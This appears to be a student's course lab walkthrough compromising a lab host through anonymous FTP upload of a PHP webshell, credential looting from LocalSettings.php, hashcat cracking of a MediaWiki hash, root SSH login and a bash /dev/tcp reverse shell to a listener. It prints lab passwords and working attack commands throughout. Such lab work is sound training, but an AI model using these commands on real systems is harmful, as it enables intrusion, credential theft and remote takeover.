# Week 7 — Exploiting pippin.shire.org (10.0.5.25)

### Step 1 — Port Scan with Nmap
```bash
sudo nmap -sV -sC -p- -T4 10.0.5.25 -oN pippin-scan.txt
```

| Flag | Meaning |
|---|---|
| `-sV` | Detect service versions |
| `-sC` | Run default scripts |
| `-p-` | Scan all 65535 ports |
| `-T4` | Aggressive timing |
| `-oN` | Save output to file |

<img width="635" height="206" alt="image" src="https://github.com/user-attachments/assets/4e05b032-74ca-4b89-a82e-6917da805d1e" />


---

### Step 2 — Interact with Services via Client Applications
<img width="635" height="283" alt="image" src="https://github.com/user-attachments/assets/74e78d71-0ea5-4985-9b55-794bf3397557" />

Navigate to `http://10.0.5.25` in Firefox to view the hosted web application.

<img width="643" height="209" alt="image" src="https://github.com/user-attachments/assets/52ec8b32-a8dd-4ea0-b7d0-7627edaad2c8" />

SSH to 10.0.5.25 (you won't be able to login...yet)

---

### Step 3 — Web Directory Enumeration
```bash
dirb http://10.0.5.25 -r

gobuster dir -u http://10.0.5.25 -w /usr/share/wordlists/dirb/common.txt
```

<img width="481" height="522" alt="image" src="https://github.com/user-attachments/assets/ce47c369-2d8c-44c5-8585-cbe8bba4f36f" />

Look for `/webdav`, `/uploads`, `/files`, or admin panels.
## Phase 2: Remote Code Execution via Misconfigured WebDAV

### Step 4 — Upload a Test File
```bash
# Login using ftp
ftp 10.0.5.25 # Hit enter for no password
ftp>

# Navigate to upload directory
cd upload
ls

# Now Upload your file
PUT dyl_test.txt
```

---

### Step 5 — Remote Code Execution via PHP Webshell

On Apache servers, any `.php` file uploaded there gets executed when browsed.
```bash
# We can take the simple backdoor php script on our machine to upload it into the web server.
 cp /usr/share/webshells/php/simple-backdoor.php .
 mv simple-backdoor.php testfile2.php
 ftp 10.0.5.25 #user=ftp / enter for password
 # in the ftp console
 ftp> cd upload
 ftp> put testfile2.php
 ls  # verify
 exit
# Read /etc/passwd
```


On Firefox

`http://10.0.5.25/upload/testfile2shell.php?cmd=cat+/etc/passwd`

<img width="638" height="412" alt="image" src="https://github.com/user-attachments/assets/f683b227-d86a-498c-be62-ca699285d00a" />


---

## Phase 3: Loot — Finding Sensitive Data

### Step 6 — Find Credentials in Web App Config Files
```bash
# Login to webpage
ftp 10.0.5.25
ls
# Look for LocalSettings.php
GET LocalSettings.php # Copy to local machine
exit
```
<img width="632" height="159" alt="image" src="https://github.com/user-attachments/assets/5a41535c-1b85-4952-92c0-18e057d6e7bb" />

Now on kali machine:
`cat LocalSettings.php`

Look for database credentials stored in plaintext:
```php
// What to look for:
$db_host = 'localhost';
$db_user = 'webapp';
$db_pass = 'SomePassword123';
$db_name = 'appdb';
```
<img width="285" height="133" alt="image" src="https://github.com/user-attachments/assets/328beb7e-5866-4dc0-b7fc-8ed19b83b615" />

---

### Step 7 — SSH as an Authorized User, Capture User Flag
```bash
ssh peregrin.took@10.0.5.25
password: 1Tookie
# Once logged in
ls   # You should see user-flag.txt
cat user-flag.txt
```
<img width="633" height="156" alt="image" src="https://github.com/user-attachments/assets/92196b1d-e12c-469e-abf7-20b9cf4356a8" />
<img width="430" height="81" alt="image" src="https://github.com/user-attachments/assets/fbb4d9f6-a4ba-4d28-ac37-7dc586732c32" />

---

## Phase 4: Elevation — Internal Database Enumeration

### Step 8 — Connect to Internal MySQL/MariaDB

The database is bound to localhost — not visible externally in nmap. Use creds from Deliverable 6:
```bash
mysql -u root -p 1Tookie
```
```sql
SHOW DATABASES;
USE [db_name];
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users;
```

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/2396bcb0-ce8f-467a-a70a-140a17f5a818" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/06c6947f-7c8b-4d56-a8fb-9c1f441c04c1" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/680d5136-85a5-4f78-ba57-7f61a0811505" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/43ec5733-4741-4fd1-9220-38069a6c2a54" />

Copy the pippin hash into a txt file on kali machine

`:pbkdf2:sha512:30000:64:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==`

You need to reformat the hash so it actually works with hashcat. This link [here](https://forum.hashkiller.io/index.php?threads/25-reward-need-help-in-formatting-modifying-mediawiki-pbkdf2-sha512-hashes.32787/) showed me how to do it So in this case, I took out the "pbkdf2" and the "64" from the hash. Leaving just the parts hashcat needs.

I made a new file called hash.txt which it's contents looked like this:

`sha512:30000:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==`

<img width="636" height="68" alt="image" src="https://github.com/user-attachments/assets/8af03ee1-e253-41fe-a1c6-228ab138cb8b" />

I used our professor's hint to shorten the rockyou.txt list down. The password begins with a lowercase p so I ran:

`grep '^p' rockyou.txt > rockyoushort.txt`

<img width="369" height="73" alt="image" src="https://github.com/user-attachments/assets/417e295c-4361-47ec-b751-660e0feaab6c" />

---

## Phase 5: Advanced Hash Cracking

### Step 9 — Crack the Hash with Hashcat
```bash
# Crack with rockyoushort
hashcat -m 12100 -a 0 -w 3 -o pippincracked.txt hash.txt rockyoushort.txt
```

<img width="624" height="134" alt="image" src="https://github.com/user-attachments/assets/d51813b4-8f08-4267-8131-ea9edd448d70" />

The password was `palentir` for the mysql user Pippin
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/31de7976-1564-4baf-a79e-437aad0bbb2b" />

Now you can login on the webpage, i created a sample page because I was the first to login :D
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/24e4336d-7824-47a7-ae01-c35ff916b3d3" />

We can also login to root using `ssh 10.0.5.25` and use `palentir` as the password.
<img width="727" height="246" alt="image" src="https://github.com/user-attachments/assets/b29d37cb-7e5d-468e-a709-b873b48abe2e" />

---

## Challenge: Reverse Shell
```bash
# On Kali set up listener
nc -lvnp 4444

# Curl using webshell script
curl "http://10.0.5.25/upload/dylwebshell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.0.17.29/4444+0>%261'"
```

<img width="803" height="55" alt="image" src="https://github.com/user-attachments/assets/a5dc8e7e-f99b-4867-8aee-95fd7cca234d" />

<img width="515" height="160" alt="image" src="https://github.com/user-attachments/assets/bed48f7b-c15c-4769-8a39-428a87db6221" />

Once in you have complete access to the system with minimal perms but you can find some valuable information for vulnerabilities.

# Assignment 7.1 Webshells

<img width="514" height="473" alt="image" src="https://github.com/user-attachments/assets/5a67bbc0-cbac-4090-9294-795a9b429557" />
<img width="666" height="227" alt="image" src="https://github.com/user-attachments/assets/52ab4c53-8f8b-4e6f-84da-28b4097aa7b4" />
<img width="454" height="131" alt="image" src="https://github.com/user-attachments/assets/d6f32400-938b-44bb-9782-708cf23ed19d" />
<img width="617" height="277" alt="image" src="https://github.com/user-attachments/assets/e70da3e1-77c7-4456-aede-a317158145a5" />
